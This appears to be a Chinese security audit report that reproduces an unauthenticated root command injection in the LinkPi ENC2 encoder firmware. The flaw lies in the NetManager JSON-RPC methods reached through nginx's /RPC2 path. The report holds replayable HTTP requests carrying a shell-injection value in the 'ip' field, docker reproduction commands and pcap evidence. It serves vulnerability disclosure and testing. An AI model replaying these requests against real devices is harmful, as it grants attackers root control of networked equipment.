# VULN-netmanager-rpc-cmd-injection —— LinkPi ENC2 20260930 nginx `/RPC2` 反代未认证命令注入（NetManager JSON-RPC `dhcpDone` → `system("echo … > /etc/hostname")`，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:7a46fd63a3ae2a8774f7387ef156aa8310e6b8ccec33344009f08ef67eb855be`）
- 发现来源：本轮自审（nginx `web.conf` 的 `/RPC2` 反代 + vendor `/link/bin/NetManager`）
- 漏洞组件：`/link/bin/NetManager`（Qt JSON-RPC daemon，`JsonRPCServer`，object `net`，
  监听 `127.0.0.1:6002`），经 nginx `web.conf` 第 25–28 行
  `location /RPC2 { proxy_pass http://127.0.0.1:6002/RPC; }` 暴露在 **80 端口**，无任何认证。
- 根因（两条 vendor 代码路径的组合）：
  1. `Worker::update(QString json)`（`/link/bin/NetManager` 0x1a824，JSON-RPC 方法 `net.update`）
     把请求里的 JSON 解码成 `QVariantMap` 后写入 `Worker+0x14`（`m_state`）并调用
     `LinkObject::setData()`（同时原样写 `/link/config/netManager.json`）。
     **`net.update` 不做任何认证，也不校验 map 的形状。**
  2. `Worker::onNewEvent(QString type, QVariant)`（0x17fac，JSON-RPC 方法
     `net.onNewEvent`，槽）在 `type == "dhcpDone"` 时调用 `LinkObject::invoke("getState")`，
     然后读 `m_state["interface"][ m_state["gw"].toString() ]["ip"].toString()`
     拼出字符串
     `"echo " + <ip> + " > /etc/hostname"`
     （`"echo "` @0x18c18、`" > /etc/hostname"` @0x18c74），在 0x18d1c 调 **`system()`**，
     紧接着 0x18d48 调 `system("hostname -F /etc/hostname")`。
     `<ip>` 未加引号，直接进 shell。
  - `m_state` 完全由 `net.update` 的请求 JSON 控制 → `ip` 字段 = 任意 shell 命令；
    NetManager 以 root 运行 → 未认证 root 命令执行。
- 触发（全部经 nginx 80 端口、未认证）：
  1. `POST /RPC2` JSON-RPC `net.update`，params[0] 为 JSON 字符串
     `{"gw":"<key>","interface":{"<key>":{"ip":"A; id > /link/config/<probe>.txt; #"}}}`
  2. `POST /RPC2` JSON-RPC `net.onNewEvent`，params `["dhcpDone","x"]`
  - shell 实际执行：`echo A; id > /link/config/<probe>.txt; # > /etc/hostname`
- 可观察现象：
  - 对照 1：`GET /dashboard.php` → 302 `/login.php`（Web UI 有 `session.php` 会话门）
  - 对照 2：触发前 `GET /config/<probe>.txt` → 404
  - 触发：`net.update` → `{"result": true}`；`net.onNewEvent` → `{"result": null}`
  - 读回：`GET /config/<probe>.txt` → `uid=0(root) gid=0(root) groups=0(root),1001(audio)`
  - 来源：注入命令写 `/proc/net/tcp` 到 `/link/config/<src>`，读回显示
    `172.17.0.21:80 <- 192.168.65.1:<port> ESTABLISHED`（非回环的 Docker 转发客户端地址）
- 证据：`evidence/VULN-netmanager-rpc-cmd-injection.pcap`（见 §5）、
  `poc/VULN-netmanager-rpc-cmd-injection.py`、本报告
- 估计严重度：CWE-78（OS 命令注入）→ root RCE，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界

- 前置条件：
  - **NetManager 必须处于运行状态**。真实固件启动脚本 `/link/shell/init.sh` 第 16 行
    无条件执行 `/link/bin/NetManager &`，`/link/shell/app.sh` 的 `default_programs` 也包含
    `/link/bin/NetManager`（守护拉起）；即出厂设备默认运行该 daemon。
  - 本实验镜像（`entry.sh` 只启动 php-fpm 与 nginx，见 `REPORT-CVE-2026-155911.md` §3）
    没有自动拉起该 daemon，因此**在实验容器内按固件启动方式手工启动它**（不改镜像、不加
    特权、不发布新端口）：
    ```bash
    docker exec -d linkpi_enc2_20260930 sh -c \
      'LD_LIBRARY_PATH=/usr/qt/lib /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
    ```
    之后 nginx 的 `/RPC2`（80 端口）即把请求反代到 `127.0.0.1:6002`。
- 不需要的条件：无需会话、无需 Digest、无需任何 header/凭据；不需要设备重启。
- 不覆盖的路径：
  - 未启动的其它 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、
    `/RPC5`→7010 PTZ、`/RPC6`→7020 Monitor、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger、
    `/RPC9`→7050）见 §7。
  - NetManager 其它方法（`net.getState` / `net.scanWifi` / `net.setSimpleWifi` / `net.update`
    的任意落盘）未发现同等命令执行影响，列为候选（§7）。

## 3. 复现环境

- 固件/镜像（ENC2 20260930）：
  - 固件 zip sha256 `cf6a085a4e20d24c71d0e7503679e89387117c6ca2ec0040d9f825809aae9f59`；
    `rootfs.img` sha256 `b4e64cde528e01891c0be4c4f639727f4610abb23de42ae279295dc585e8e146`
  - 镜像 `linkpi-enc2:20260930`，digest
    `sha256:7a46fd63a3ae2a8774f7387ef156aa8310e6b8ccec33344009f08ef67eb855be`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57232）；nginx/1.22.1、PHP/8.0.28
- 本轮改动：**仅实验容器内**启动 vendor `/link/bin/NetManager`（见 §2），镜像未改；
  容器内 `/link/config/netManager.json` 会被 `net.update` 重写（这是漏洞自身的效果）。
- 容器内观察到的副作用（如实记录）：
  - `net.getState()`（`{gw, interface}`）在 `net.update` 之后不是同步刷新（经 LinkObject
    排队处理），PoC 用有界轮询等 `result["gw"] == <key>` 再发 `net.onNewEvent`。
  - 若 state 的 `interface` 里写了真实网卡名（如 `eth0`），`dhcpDone` 分支还会对每个接口
    执行 `ip addr del <ip>/32 dev eth0` / `ip rule add from <ip> table 2`，随后 NetManager 在 qemu 下 SIGSEGV（`ip: can't talk to rtnetlink` 之后）。
    PoC 用不存在的网卡名 `nmk_<hex>` 作为 `gw`/`interface` 键，避开网卡重配路径，
    命令执行点不受影响，daemon 也不会退出。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2_20260930 <image>
PORT=$(docker port linkpi_enc2_20260930 80/tcp | sed 's/.*://')
# 按固件 init.sh 的方式启动 vendor NetManager（镜像 entry.sh 不启动它）
docker exec -d linkpi_enc2_20260930 sh -c \
  'LD_LIBRARY_PATH=/usr/qt/lib /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等到 127.0.0.1:6002 在容器内 listen：
docker exec linkpi_enc2_20260930 sh -c 'grep -q ":1772 " /proc/net/tcp && echo LISTEN'
bash $KIT/scripts/repro-verify.sh poc/VULN-netmanager-rpc-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-netmanager-rpc-cmd-injection \
    --capture-port "$PORT" --iface lo0 --project . --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（每次运行随机 `probe`/`srcprobe`/`gw` 名，全部带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /config/nm_<8hex>.txt` | 404（对照） |
| 3 | `POST /RPC2` `net.update`（params = 含注入命令的 state JSON） | 200 `{"result":true}` |
| 4 | `POST /RPC2` `net.getState`（轮询，最多 6s） | `result.gw == nmk_<hex>` |
| 5 | `POST /RPC2` `net.onNewEvent` `["dhcpDone","x"]` | 200 `{"result":null}` |
| 6 | `GET /config/nm_<8hex>.txt` | 200 `uid=0(root) gid=0(root) groups=0(root),1001(audio)` |
| 7 | 同 3–5，但 command 改为 `cat /proc/net/tcp > /link/config/nm_src_<hex>.txt`，再 GET | 200，`ESTABLISHED` 对端 `192.168.65.1` |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-f303bb32616acfc2f15c4456
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=49ffedf91b105f1d67e73df0272a4cbc; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/nm_<hex>.txt` → 404

```http
GET /config/nm_1d3a0488.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-f303bb32616acfc2f15c4456
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发 A：未认证 `POST /RPC2` `net.update`，state JSON 的 `interface.*.ip` 拼 `; id > /link/config/nm_<hex>.txt`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 179
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-f303bb32616acfc2f15c4456
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.update", "params": ["{\"gw\": \"nmk_0e0e26\", \"interface\": {\"nmk_0e0e26\": {\"ip\": \"A; id > /link/config/nm_1d3a0488.txt; #\"}}}"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": true
}
```

### 第 4 步：触发 B：`POST /RPC2` `net.onNewEvent`（`["dhcpDone", "x"]`）→ NetManager 对事件参数 `system()`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 84
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-f303bb32616acfc2f15c4456
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.onNewEvent", "params": ["dhcpDone", "x"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 5 步：读回：`GET /config/nm_<hex>.txt` → `uid=0(root)`

```http
GET /config/nm_1d3a0488.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-f303bb32616acfc2f15c4456
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 6 步：来源：`GET /config/nm_src_<hex>.txt`

```http
GET /config/nm_src_af4ebf41.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-f303bb32616acfc2f15c4456
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  27: 150011AC:0050 0141A8C0:D17A 01 00000000:00000000 00:00000000 00000000     0        0 453034660 1 000000006691932a 20 4 30 10 -1
  34: 0100007F:A49C 0100007F:1772 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-netmanager-rpc-cmd-injection.pcap`：**440 帧**；sha256 `2ab64ef374d4caf623cb835cb8cc818d601ce5109ec2befd7765b8ac71247f50`
- nonce：`RV-f303bb32616acfc2f15c4456`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 头 **32** 处，等于本次 PoC 给出的带 nonce 请求数，证明抓包来自本次运行）
- 抓包：iface `lo0`，filter `tcp port 57232`（宿主发布端口）
- 逐帧（`tshark` 复核；32 个 HTTP 请求、32 条 TCP 会话、共 440 帧）：
  - 28 × `POST /RPC2`（全量请求见 `关键步骤 HTTP 报文`）
  - 2 × `GET /config/nm_<hex>.txt`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /dashboard.php`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /config/nm_src_<hex>.txt`（全量请求见 `关键步骤 HTTP 报文`）
  - 无 HTTP 响应的 `/flv` 长连接由 PoC 在 ~80 ms 后主动断开；计数/内存观察走容器内 `127.0.0.1:8888/stat` 与 `/proc/<pid>/status`（见 §5.2）

### 5.2 关键响应 / 日志

- `net.update` 响应：`{"id": 1, "jsonrpc": "2.0", "result": true}`
- `net.onNewEvent` 响应：`{"id": 1, "jsonrpc": "2.0", "result": null}`
- 读回：`GET /config/nm_<probe>.txt` →
  `uid=0(root) gid=0(root) groups=0(root),1001(audio)`
- 容器内 NetManager 日志（`/tmp/netmgr*.log`）：
  - `" dhcp done, save config"`（`qDebug` 输出，证明进了 `dhcpDone` 分支）
  - `A`（注入命令行 `echo A; id > ...; #` 的第一段输出）
- `/proc/net/tcp`（经同一注入写出）：
  `('172.17.0.21', 80, '192.168.65.1', <port>)` —— 非回环来源

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /config/<probe>.txt` | 404 | 404 |
| 触发 A | `POST /RPC2 net.update`（未认证 state JSON） | 200 `result=true` | 200 `true` |
| 同步 | `net.getState` 轮询 | `result.gw == <key>` | 命中 |
| 触发 B | `POST /RPC2 net.onNewEvent ["dhcpDone","x"]` | 200 `result=null` | 200 `null` |
| 读回 | `GET /config/<probe>.txt` | 200 含 `uid=0(root)` | 200 命中 |
| 来源 | 注入写 `/proc/net/tcp` 后读回 | 非回环 ESTABLISHED 客户端 | `192.168.65.1` |

## 7. 本轮其他已测候选（未出条目，如实记录）

> 说明：本节候选来自 ENC1 20260930 同源代码面的上一轮审计记录；ENC2 本轮未对该节各项逐条重测，本节不作为本条结论的依据。

- 非 PHP 面 / nginx 反代后端（本轮主题）：
  - **NetManager**（6002，`/RPC2`）：除本条外，`net.onNewEvent` 的第二个参数是 `QVariant`，
    经 JSON-RPC `JsonRPCServer::convertArgs` 的 `QString→QVariant` 转换可以调用（本条用到）；
    JSON 对象 map 直接作为 `QVariant` 参数时 `convertArgs` 会按 `QVariant::nameToType("QVariant")`
    比较失败、把变体原样传入，出现 Qt 警告 `Trying to construct an instance of an invalid type`，
    不能把 map 直接送进槽（非必要——`net.update` 已能把 state 写进 `m_state`）。
    `net.setSimpleWifi(ssid, passwd)`、`net.scanWifi`、`net.getState` 未发现 exec/文件写。
  - **Encoder**（6001，`/RPC`）：`Link::init` → `AntiCopy()`（libLinkBase 0x1e534）读
    `/link/config/board.json` 的 `interfaceV`/`interfaceA`；缺项走 `McuCheck::check()`
    （串口 MCU）5 次失败后 `QCoreApplication::quit`，`Link::init` `qFatal("init error")`。
    实测把容器内 `board.json` 改成 `{"interfaceV":{},"interfaceA":{}}` 可绕过 `init error`
    （随后又需 `QT_QPA_PLATFORM_PLUGIN_PATH=/usr/qt/plugins/platforms`、`QT_QPA_PLATFORM=offscreen`
    才过 Qt 平台插件），但随后卡在 HiSilicon MPP：`open sys: No such file or directory` /
    `HI_MPI_SYS_Exit failed 0x2` / `init system failed` → 容器无内核 MPP 驱动，**硬件依赖，
    无法在容器内起**。Encoder 的 `Config::loadConfig` 确有 `system("cp ... ...bak")` 拼接和
    若干 RPC 方法，留作候选。
  - **PortCtrl**（6003，`/RPC3`）：`Worker::loadConfig` 里 `system("iptables -F -t nat")`、
    `system(sprintf("iptables -t nat -A PREROUTING -p tcp --dport %d -j DNAT --to :%d", ...))`
    端口用 `toInt()`，无注入；容器内 iptables 失败（无 netfilter）后进程段错误。
    另 `port.update(json)` 仅写配置。
  - **mqtt**（6004，`/RPC4`）：容器内一启动即段错误（`qemu uncaught signal 11`），未起。
  - **PTZ**（7010，`/RPC5`）：未认证可达（`ptz.script` 返回 `{"code":0,"msg":"执行成功"}`）；
    `ptz.onCheckOnvifDevice(ip,user,pass)`/`onGetOnvifDevices` 会对给定 IP 发 ONVIF SOAP
    （SSRF 候选，未形成 ≥7.0 影响证据，未实测外发确认）。无 `system`/`/bin/sh` 引用。
  - **Monitor**（7020，`/RPC6`）：`gpio.update(json)` 仅写固定路径 `/link/config/button.json`；
    `remote.onEvent(type,msg)` 的 `QVariant` map 同类型障碍；`RemoteStandard::direct` 的
    `system("fw_setenv led_enable ...")` 拼接的是内部常量；`Remote` websocket 7857 未创建。
  - **OLED**（7030，`/RPC7`）：未认证可达（`oled.getOledType` → `{"height":64,"type":"ZJY64128","width":120}`）；
    `onReceiveNotify(msg, keepTime)` 纯显示，无 exec/文件。
  - **Logger**（7040，`/RPC8`）：`VirtualTerminal::redirect` 要 `TIOCCONS`，容器内无
    `CAP_SYS_ADMIN` 时 `exit(1)`（`/tmp` 日志），进程起不来；未实测 RPC 面（仅 `getLogs/clearLogs`）。
  - **websocket** `/socket.io`（7857，Monitor Remote）与 `/logger.io`（7859，Logger）：
    后端未监听（Remote/Logger 未起）；`/webrtc`（8081）后端 `rtc` 未起；
    `rtmp` 1935 / `8888` / `8801` / `8802` / `88` 未在镜像中启动。
  - **onvif**（`/link/bin/onvif/*`）、`tailscaled`、`frpc`、`rtty`、`Scriptor` 等：未启动；
    其中 onvif 需 `eth` 参数与 `service.json onvif=true` 的 init 流程，未实测。

## 8. 参考

- 固件 `/link/bin/NetManager`（0x17fac `Worker::onNewEvent`、0x1a824 `Worker::update`、
  0x18c18/0x18c74/0x18d1c/0x18d48 的 `echo `/` > /etc/hostname`/`system`），
  `/usr/lib/libLinkBase.so.1.0.0`（`JsonRPCServer`、`LinkObject::invoke/setData`），
  `/usr/nginx/conf/web.conf` 第 25–28 行（`/RPC2` → `127.0.0.1:6002/RPC`），
  `/link/shell/init.sh` 第 16 行（`/link/bin/NetManager &`）
- `REPORT-CVE-2026-155911.md`（镜像/固件环境）、`REPORT-VULN-uploadpatch-tar-symlink-rce.md` §7
  （上轮把 `/RPC*` 记为「容器内无后端监听」的候选，本条为对该候选的实测）
